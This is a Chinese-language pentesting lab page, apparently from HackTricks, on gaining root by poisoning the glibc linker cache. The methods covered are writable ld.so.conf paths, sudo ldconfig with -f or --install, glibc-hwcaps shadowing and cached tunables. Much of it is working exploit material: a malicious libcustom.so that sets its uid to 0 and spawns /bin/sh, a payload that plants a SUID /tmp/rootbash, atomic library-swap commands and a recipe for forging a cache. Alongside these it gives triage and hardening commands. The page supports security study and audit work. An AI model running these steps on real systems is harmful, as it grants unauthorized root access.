# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>ld.so 提权利用示例

{{#include ../../banners/hacktricks-training.md}}

此页面是一个专门的实验，用于演示如何通过 **`/etc/ld.so.conf` 或 `ldconfig` 污染系统链接器缓存**。有关缺失库注入、可写的 `RPATH`/`RUNPATH`、`LD_PRELOAD` 以及其他通用 SUID 链接器滥用，请参阅 [SUID 共享库与链接器滥用](suid-shared-library-and-linker-abuse.md)。

## <span class="translation-source-anchor" id="prepare-the-environment"></span>准备环境

在以下部分中，你可以找到我们将用于准备环境的文件代码。

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. 在你的计算机上，在同一文件夹中**创建**这些文件
2. **编译** **库**：`gcc -shared -o libcustom.so -fPIC libcustom.c`
3. 将 `libcustom.so`**复制**到 `/usr/lib` 并刷新缓存：`sudo cp libcustom.so /usr/lib && sudo ldconfig`（需要 root 权限）
4. **编译** **可执行文件**：`gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>检查环境

检查 _libcustom.so_ 是否从 _/usr/lib_ **加载**，以及你是否可以**执行**该二进制文件。

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>实用的排查命令

攻击真实目标时，请确认二进制文件需要的**确切库名**、加载器**当前解析**到的内容，以及哪些已配置路径可写；不要修改正在使用的缓存。<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

仅对**可信**可执行文件使用 `ldd`。某些实现或非典型 ELF 解释器可能导致它执行攻击者控制的代码；`objdump -p ./file | grep NEEDED` 可以安全地列出直接依赖项。对于可信目标，使用发现的解释器调用 `--list` 可以显示实际的解析结果。将该输出与 `--inhibit-cache --list` 的结果进行比较：如果两者不同，即可证明该对象是由 `/etc/ld.so.cache` 选中的，而不是通过常规搜索路径规则选中的。<sup>[[1]](#references)[[4]](#references)</sup>

几个需要注意的问题：

- `sudo echo ... > /etc/ld.so.conf.d/x.conf`通常**不起作用**，因为
  重定向是由当前 shell 执行的。请改用
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf`。
- **SUID/特权**二进制文件会以**安全执行模式**运行：`LD_LIBRARY_PATH`
  会被忽略，而 `LD_PRELOAD` 会受到限制（包含斜杠的名称会被
  忽略，并且只有位于标准目录中、设置了 setuid 标记的库才可以
  预加载）。root 运行 `ldconfig` 后，列在
  `/etc/ld.so.conf` 中的目录可能会被加入 `/etc/ld.so.cache`，因此此项错误配置
  仍可能影响特权程序。<sup>[[1]](#references)[[2]](#references)</sup>
- 除非 `/etc/suid-debug` 文件存在，否则安全执行模式也会忽略 `LD_DEBUG`。因此，应从等效的非 SUID 运行中收集跟踪信息，而不要指望特权执行时会输出信息。<sup>[[1]](#references)</sup>
- 在 glibc 2.33 及更新版本中，动态加载器还提供
  `--list-diagnostics`，可输出机器可读的加载器诊断信息以及
  内置搜索路径信息，帮助排查劫持未按预期生效的情况。<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>缓存与 SONAME 限制

`ldconfig` 不会缓存已配置目录中的所有任意文件：它会检查 ELF 头，识别名称符合 `lib*.so*` 或 `ld-*.so*` 的文件，并要求存在符合惯例的 `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12` 链。因此，注入的对象必须具有目标架构/类别、完全匹配的 `DT_NEEDED` 名称（通常是其 `DT_SONAME`），以及受害进程会解析的所有符号/版本。<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

优先使用此示例中的目标专用库。用不完整的对象遮蔽常见的 SONAME，可能会破坏所有在预期的特权目标运行之前解析它的进程。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>缓存路径持久化与原子替换

缓存记录的是**库名到路径名**的映射；它不会嵌入共享对象。攻击者控制的路径名被缓存后，只要替换该确切路径上的对象，新启动的进程就会受到影响，无需再次运行 `ldconfig`。这就能利用一种实用的检查与使用时间差模式：在管理员重建或检查缓存期间，先放置一个有效库，然后用原子重命名的方式将载荷替换上去。现有进程仍会保留已映射的对象。<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

同样，仅从 `ld.so.conf` 中删除恶意配置行，并不会自动清除已写入的条目：管理员必须移除不受信任的对象、修复所有权/写入权限，并重建缓存。使用上文的 `--inhibit-cache` 对比，区分陈旧的缓存条目和仍然生效的配置路径。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>利用

在此情景中，假设管理员在某个 
文件中添加了一个易受攻击的条目，该文件位于 `/etc/ld.so.conf.d/` 下，并由系统的 
`/etc/ld.so.conf` 包含。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

易受攻击的目录是 _/home/ubuntu/lib_（我们对此目录有写入权限）。\
**下载并编译**以下代码，并将其放在该路径中：

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

如果你预计 **root**（或其他特权账户）稍后会执行这个易受攻击的二进制文件，通常最好留下一个**由 root 所有的文件**，而不是启动交互式 shell。例如：

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

之后，在特权执行发生后，你可以使用 `/tmp/rootbash -p`。

现在我们已在配置错误的路径中**创建了恶意的 libcustom 库**，必须通过一次成功的特权 **`ldconfig`** 运行来重建默认缓存。只有在本地启动过程中确实会调用它的情况下，重启才有帮助；否则，请等待管理员操作，或者在有不安全的 sudo 规则可用时使用该规则。<sup>[[2]](#references)</sup>

发生这种情况后，**再次检查** `sharedvuln` 可执行文件从哪里加载 `libcustom.so` 库：

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

如你所见，它**从 `/home/ubuntu/lib` 加载该库**；如果任何用户执行它，shell 就会启动：

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> 请注意，在此示例中，我们尚未提升权限；但通过修改要执行的命令，并**等待 root 或其他特权用户执行这个易受攻击的二进制文件**，我们就能提升权限。

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>现代 `glibc-hwcaps` 遮蔽机制

从 glibc 2.33 开始，加载器可以优先使用 `glibc-hwcaps/<level>/` 中、位于**每个库搜索目录**下的优化库。因此，仅检查 `/home/ubuntu/lib` 并不足够：可写且兼容的子目录，例如 `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/`，在被 `ldconfig` 编入索引后，可能会遮蔽基础库，而其他 CPU 仍会使用基础对象。这还可实现按架构选择性劫持；如果验证是在另一种 CPU 上进行的，就可能无法发现这一问题。<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

当前 glibc 加固指南建议避免重复的 SONAME、非默认搜索位置，以及 `glibc-hwcaps` 子目录中的对象。从审计角度看，应递归检查已配置目录及其父路径组件的所有权和可写性。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>其他错误配置——相同的漏洞

在前面的示例中，我们伪造了一种错误配置：管理员**在配置文件中将一个非特权目录设为目录，该配置文件位于 `/etc/ld.so.conf.d/`**。\
但还有其他错误配置也会导致相同的漏洞：如果你对已加载的**配置文件**拥有**写入权限**，可以在可写的 `/etc/ld.so.conf.d/` 目录中创建文件， 或者可以写入 `/etc/ld.so.conf`，就能配置并利用相同的漏洞。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>利用方式 2

**假设你拥有针对 `ldconfig` 的 sudo 权限**。`ldconfig` 接受作为位置参数的扫描目录，因此最简短的缓存投毒方式通常就是：<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

或者，`-f` 可选择另一个配置文件，同时保留默认的缓存输出位置。如果参数过滤器会阻止位置目录参数，但仍允许 `-f`，或者需要注入多个路径，这种方式就很有用：<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

现在，如**前一种利用方式**所述，**在 `/tmp` 中创建恶意库**。\
最后，让我们加载该路径，并检查二进制文件从哪里加载库：

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**如你所见，拥有针对 `ldconfig` 的 sudo 权限，就可以利用相同的漏洞。** 评估受限的 sudo 规则时，选项细节很重要：`-f` 会选择另一个配置文件，但仍会重建 `/etc/ld.so.cache`；`-C` 会将缓存重定向到其他位置；`-N` 会阻止重建缓存；`-X` 会阻止更新链接，但**除非与 `-N` 组合使用，否则仍会重建缓存**。`-n` 隐含 `-N`，因此它可以更新指定目录中的链接，但不能投毒缓存；`-r` 会在备用根目录下运行，通常不会更改主机的缓存。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44：安装预构建缓存

glibc 2.44 新增了 `ldconfig --install SOURCE`，可将预构建缓存以原子方式复制到所选的缓存目标位置（除非 `-C` 或 `-r` 更改目标，否则为主机的 `/etc/ld.so.cache`）。这使 sudoers 规则和特权包装器又多了一个危险参数：攻击者可以**不具备特权**地构造有效缓存，然后使用获准的 `--install` 调用替换系统缓存。安装路径会检查缓存魔数，但不会根据可信配置重新生成缓存条目。<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

缓存中仍然存储的是**路径名**，而不是库的字节内容，因此受害者启动时，`/tmp/libcustom.so` 必须仍然存在且兼容。因此，在 glibc 2.44 中，仅拒绝 `-f`、位置目录参数或 `-t` 的过滤器并不完整：也要拒绝 `--install`/`-I`，或者更好的做法是根本不要委派 `ldconfig`。<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44：缓存的系统级 tunables

从 glibc 2.44 开始，`ldconfig` 还会解析 `/etc/tunables.conf`，并将其中的设置作为扩展存储在 `/etc/ld.so.cache` 中。该文件接受 `include` 指令和按进程设置的过滤器。前缀用于控制作用范围：`@`/`onlysecure` 仅针对 `AT_SECURE` 进程，`$`/`nonsecure` 会排除这类进程，而 `*`/`anysecure` 则涵盖两者。**不带前缀的条目默认针对非安全进程**， 因此，攻击者必须明确使用 `@` 或 `*`，才能影响 setuid、setgid 或通过能力提升权限的程序。这使审计范围不再局限于库目录：可写的 tunables 配置文件或其包含的文件，可能会在特权缓存重建后影响之后启动的程序。<sup>[[7]](#references)[[9]](#references)</sup>

同一版本还新增了 `ldconfig -t TUNCONF`，用于选择备用的 tunables 文件；除非其他选项更改目标，否则仍会写入常规缓存。因此，试图仅阻止 `-f` 的包装脚本和 sudo 规则还必须拒绝 `-t`、任意位置参数目录、`--install` 以及对缓存输出的操纵。<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>针对目标的可调参数

`[proc:PATTERN]` 过滤器仅在可执行文件的完整 `/proc/self/exe` 路径（如果 `PATTERN` 以 `/` 开头）或基本名称匹配时，才应用以下条目。过滤器在下一个过滤器、`[]`、文件末尾或包含文件边界处结束。这样一来，受污染的缓存就不那么容易引人注意，因为可以将改变后的行为限制在一个特权受害目标上。<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

`-`/`nonoverridable` 前缀可防止 `GLIBC_TUNABLES` 覆盖缓存值；`+`/`overridable` 则恢复正常的覆盖行为。不过，对于 `AT_SECURE` 进程，该环境变量本来就会被完全忽略。应将文件格式视为特定版本的格式——glibc 项目并未承诺它是稳定接口——并在尝试定向影响之前，使用 `"$interp" --list-tunables` 列出受支持的名称和值。<sup>[[7]](#references)[[9]](#references)</sup>

这并不会自动导致任意代码执行。它是一种特权的**加载器行为操纵**原语：glibc 明确警告，系统级值可能会将安全敏感的可调参数应用于 setuid/setgid 程序，且不会针对每个可调参数进行安全筛查。应关注针对特定目标的分配器变更、CPU 加固变更或拒绝服务情形，而不要假设存在通用有效载荷。<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [ld.so(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [动态链接器加固 - GNU C 库](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Linux 手册页](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf（GNU 二进制工具）](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [动态链接器诊断（GNU C 库）](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [系统级可调参数（GNU C 库 2.44）](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [添加系统级可调参数：ldconfig 部分（补丁 v6 1/4）](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [GNU C 库 2.44 现已发布](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc 2.44 ldconfig 源码](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
